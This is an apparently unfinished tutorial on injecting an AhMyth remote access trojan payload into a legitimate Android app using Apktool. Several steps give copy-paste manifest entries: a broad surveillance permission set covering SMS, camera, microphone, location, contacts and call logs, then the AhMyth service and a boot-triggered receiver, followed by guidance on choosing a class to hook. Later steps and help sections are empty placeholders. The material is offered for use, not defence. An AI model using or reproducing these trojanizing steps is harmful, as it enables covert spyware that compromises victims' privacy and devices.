## <div align="center">Prerequisites</div>
- [Apktool](https://GitHub.com/iBotPeaches/apktool)
- A properly configured, decompiled AhMyth payload
- Patience

<br></br>
## <div align="center">Activity Based Method</div>

01. Decompile the original application using *Apktool*.
```
apktool d original.apk
```
```
java -jar apktool.jar d original.apk
```
<br></br>

#
02. Enter the decompiled application folder and open the *AndroidManifest.xml* file in an editor such as *Visual Studio Code* or *Sublime*.
<br></br>

#
03. Copy the payload permissions from the *"Payload Permissions"* dropdown tab below, and inject them with the applications existing permissions, then save the file. Follow the dropdown *"Help"* tab to view an example if you get stuck.
<details>
  <summary>Payload Permissions</summary>

```xml
<uses-permission android:name="android.permission.WAKE_LOCK"/>
<uses-permission android:name="android.permission.CAMERA"/>
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_SETTINGS"/>
<uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS"/>
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
<uses-permission android:name="android.permission.READ_SMS"/>
<uses-permission android:name="android.permission.SEND_SMS"/>
<uses-permission android:name="android.permission.RECEIVE_SMS"/>
<uses-permission android:name="android.permission.WRITE_SMS"/>
<uses-feature android:name="android.hardware.camera"/>
<uses-feature android:name="android.hardware.camera.autofocus"/>
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
<uses-permission android:name="android.permission.READ_PHONE_STATE"/>
<uses-permission android:name="android.permission.READ_CALL_LOG"/>
<uses-permission android:name="android.permission.PROCESS_OUTGOING_CALLS"/>
<uses-permission android:name="android.permission.READ_CONTACTS"/>
<uses-permission android:name="android.permission.RECORD_AUDIO"/>
<uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
<uses-permission android:name="android.permission.INSTALL_PACKAGE"/>
```
</details>

<details>
  <summary>ℹ️ Help</summary>

- Original Manifest Before Injection
Picture here
<br></br>

- Original Manifest After Injection
Picture here
</details>
<br></br>

#
04. Copy the payload *Service* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<service android:enabled="true" android:exported="false" android:name="ahmyth.mine.king.ahmyth.MainService"/>
```
<details>
  <summary>ℹ️ Help</summary>

INFO HERE
<br></br>

- Before
Picture here
<br></br>

- After
Picture here
</details>
<br></br>

#
05. Copy the payload *Receiver* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<receiver android:enabled="true" android:exported="true" android:name="ahmyth.mine.king.ahmyth.MyReceiver">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```
<details>
  <summary>ℹ️ Help</summary>

INFO HERE
<br></br>

- Before
Picture here
<br></br>

- After
Picture here
</details>
<br></br>

06. Locate the name of a suitable class for hook injection, you have three options when doing this, you can:

- A: Search the `<application>` tag for the `android:name` attribute containing the application's *Main Application Class* name.
- B: If option *A* proves unsuitable, then you can search the `<activity>` tag containing the first instance of both `android.intent.action.MAIN` & `android.intent.category.LAUNCHER` for the `android:name` attribute which contains application's *Main Launcher Activity Class* name.
- C: If both options *A* and *B* prove unsuitable, then you can search the `<activity-alias>` tags for the `android:name` attribute, one of these will contain the application's *Main Launcher Activity Class* name.

> NOTE: Keep in mind that option *C* may prove to be quite time consuming for some applications because the output you get from this step is utilised when we start locating the `*.smali` file we're going to inject our hook into later on.

- Click the dropdown tab for further information and help.

<details>
  <summary>Suitable Main Class Name Location</summary>

INFO HERE

</details>
<br></br>

07.
<br></br>

08.
<br></br>

09.
<br></br>

10.